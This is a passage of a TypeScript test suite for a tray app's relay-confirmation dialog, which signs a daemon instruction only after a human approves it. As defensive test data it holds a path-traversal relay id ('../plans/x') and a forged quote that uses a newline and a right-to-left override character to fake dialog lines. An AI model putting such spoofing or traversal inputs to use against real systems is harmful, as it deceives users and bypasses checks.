		for (const fact of ["lloyd/demo#41", "Relay from a terminal", "demo-7 · part · api", "  > migration 테스트 다시 돌려"]) {
			expect(detail).toContain(fact);
		}
		// Every line of the instruction, its own indentation kept.
		expect(detail).toContain("  Run the migration tests again.\n    Then push.");
		expect(detail).not.toContain(en["lado.presence.relay.outsidePlan"]);
		expect(calls.map(({ url, init }) => [init.method, url])).toEqual([
			["GET", `${BASE}${relayPath}`],
			["POST", `${BASE}${relayPath}/confirm`],
		]);
		const sha = createHash("sha256").update(RELAY_INSTRUCTION, "utf8").digest("hex");
		expectSigned(calls[1]!, "POST", `{"workerSessionId":"demo-7","instructionSha256":"${sha}"}`);
	});

	it("names the outside-plan reasons", async () => {
		const outside = relayDetail({ outsidePlan: true, outsidePlanReasons: ["touches docs/ which the plan does not name"] });
		const { confirmRelay, dialog } = setup({}, { relay: () => json(200, outside) });
		await confirmRelay({ relayId: RELAY_ID });
		const detail = String(dialogOptions(dialog).detail);
		expect(detail).toContain(trayCatalogs.en["lado.presence.relay.outsidePlan"]);
		expect(detail).toContain("  · touches docs/ which the plan does not name");
	});

	it("sends a long instruction with many line breaks that the daemon took", async () => {
		// The daemon counts 5,999 characters once it folds white space, and
		// stored 8,998 as sent; the quote likewise counts 1,999 and is 3,997.
		const instruction = Array.from({ length: 3000 }, () => "x").join("\n\n");
		const evidence = Array.from({ length: 1000 }, () => "y").join(" \n\t");
		expect(Array.from(instruction).length).toBeGreaterThan(8000);
		expect(Array.from(evidence).length).toBeGreaterThan(2000);
		const { confirmRelay, calls, dialog } = setup({}, { relay: () => json(200, relayDetail({ instruction, evidence })) });

		await expect(confirmRelay({ relayId: RELAY_ID })).resolves.toMatchObject({ status: "sent" });
		expect(dialog.showMessageBox).toHaveBeenCalledTimes(1);
		expect(calls.map(({ init }) => init.method)).toEqual(["GET", "POST"]);
		const sha = createHash("sha256").update(instruction, "utf8").digest("hex");
		expectSigned(calls[1]!, "POST", `{"workerSessionId":"demo-7","instructionSha256":"${sha}"}`);
	});

	it("refuses an answer longer than any relay request the daemon takes", async () => {
		const tooLong = "x".repeat(128 * 1024 + 1);
		for (const answer of [relayDetail({ instruction: tooLong }), relayDetail({ evidence: tooLong })]) {
			const { confirmRelay, calls, dialog } = setup({}, { relay: () => json(200, answer) });
			await expect(confirmRelay({ relayId: RELAY_ID })).resolves.toMatchObject({ status: "error", code: UNREADABLE });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls).toHaveLength(1);
		}
	});

	it("signs nothing for a relay that no longer waits or whose deadline passed", async () => {
		for (const state of ["delivered", "rejected", "expired", "failed", "sending"] as const) {
			const { confirmRelay, calls, dialog } = setup({}, { relay: () => json(200, relayDetail({ state })) });
			await expect(confirmRelay({ relayId: RELAY_ID }), state).resolves.toMatchObject({ status: "error", code: "LADO_RELAY_NOT_AWAITING" });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls).toHaveLength(1);
		}
		for (const confirmBy of [new Date(1_792_399_940_000).toISOString(), "not a time", null]) {
			const { confirmRelay, calls, dialog } = setup({}, { relay: () => json(200, relayDetail({ confirmBy })) });
			await expect(confirmRelay({ relayId: RELAY_ID }), String(confirmBy)).resolves.toMatchObject({
				status: "error",
				code: "LADO_RELAY_CONFIRM_EXPIRED",
			});
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls).toHaveLength(1);
		}
	});

	it("refuses an untrusted sender, a bad id and an unreadable answer before it signs anything", async () => {
		const untrusted = setup();
		await expect(untrusted.confirmRelay({ relayId: RELAY_ID }, { id: 99 })).resolves.toMatchObject({
			status: "error",
			code: "LADO_PRESENCE_UNTRUSTED_SENDER",
		});
		expect(untrusted.fetch).not.toHaveBeenCalled();

		for (const relayId of ["", "../plans/x", "rly 1", 41, null]) {
			const { confirmRelay, fetch } = setup();
			await expect(confirmRelay({ relayId }), JSON.stringify(relayId)).resolves.toMatchObject({ status: "error", code: "LADO_RELAY_INVALID" });
			expect(fetch).not.toHaveBeenCalled();
		}

		for (const answer of [relayDetail({ id: "lado-relay-other" }), relayDetail({ instruction: "  " }), relayDetail({ workerSessionId: "" }), { relay: null }]) {
			const { confirmRelay, calls, dialog } = setup({}, { relay: () => json(200, answer) });
			await expect(confirmRelay({ relayId: RELAY_ID })).resolves.toMatchObject({ status: "error", code: UNREADABLE });
			expect(dialog.showMessageBox).not.toHaveBeenCalled();
			expect(calls).toHaveLength(1);
		}
	});

	it("keeps line breaks and direction controls in the quoted sentence from faking the dialog's lines", async () => {
		const forged = relayDetail({ evidence: "ok\nWorker: demo-9‮" });
		const { confirmRelay, dialog } = setup({}, { relay: () => json(200, forged) });
		await confirmRelay({ relayId: RELAY_ID });
		const detail = String(dialogOptions(dialog).detail);
		expect(detail).toContain("  > ok\n  > Worker: demo-9");
		expect(detail).not.toContain("\nWorker: demo-9");
		expect(detail).not.toContain("‮");
	});

	it("signs nothing when the human cancels", async () => {
		const { confirmRelay, calls, dialog } = setup();
		dialog.showMessageBox.mockResolvedValueOnce({ response: 0, checkboxChecked: false });
		await expect(confirmRelay({ relayId: RELAY_ID })).resolves.toEqual({ status: "cancelled" });
		expect(calls.map(({ url }) => new URL(url).pathname)).toEqual([relayPath]);
	});

	// #51: the relay's dialog goes through the same one-at-a-time guard, so a
	// relay asked for while a plan approval is open is cancelled, not stacked.
	it("cancels and sends nothing while another confirmation is open", async () => {
		const { approve, confirmRelay, calls, dialog } = setup();
		let answer: (value: { response: number; checkboxChecked: boolean }) => void = () => {};
		dialog.showMessageBox.mockImplementationOnce(
			() => new Promise<{ response: number; checkboxChecked: boolean }>((resolve) => { answer = resolve; }),
		);
		const plan = approve({ revisionId: "lado-plan-1" });
		await vi.waitFor(() => expect(dialog.showMessageBox).toHaveBeenCalledTimes(1));

		await expect(confirmRelay({ relayId: RELAY_ID })).resolves.toEqual({ status: "cancelled" });
		expect(dialog.showMessageBox).toHaveBeenCalledTimes(1);
		expect(calls.filter(({ url, init }) => init.method === "POST" && new URL(url).pathname === `${relayPath}/confirm`)).toEqual([]);

		answer({ response: 0, checkboxChecked: false });
		await plan;
	});

	it("returns the daemon's refusal of the confirmation", async () => {
		const refusal = { error: "conflict", code: "LADO_RELAY_CONFIRM_MISMATCH", message: "The instruction changed." };
		const { confirmRelay } = setup({}, { relayConfirm: () => json(409, refusal) });
		await expect(confirmRelay({ relayId: RELAY_ID })).resolves.toEqual({ status: "error", code: refusal.code, message: refusal.message });
	});

	it("words the confirmation from main's catalog in every language", async () => {
		for (const locale of ["en", "zh-CN", "ja", "ko", "es", "fr", "de", "pt-BR"] as const) {
			const { confirmRelay, dialog } = setup({ locale: () => locale });
			await confirmRelay({ relayId: RELAY_ID });
			const catalog = trayCatalogs[locale];
			expect(dialogOptions(dialog), locale).toMatchObject({
				message: catalog["lado.presence.relay.title"],
				buttons: [catalog["lado.presence.cancel"], catalog["lado.presence.relay.send"]],
			});
			expect(String(dialogOptions(dialog).detail), locale).toContain(catalog["lado.presence.relay.next"]);
		}
	});
});
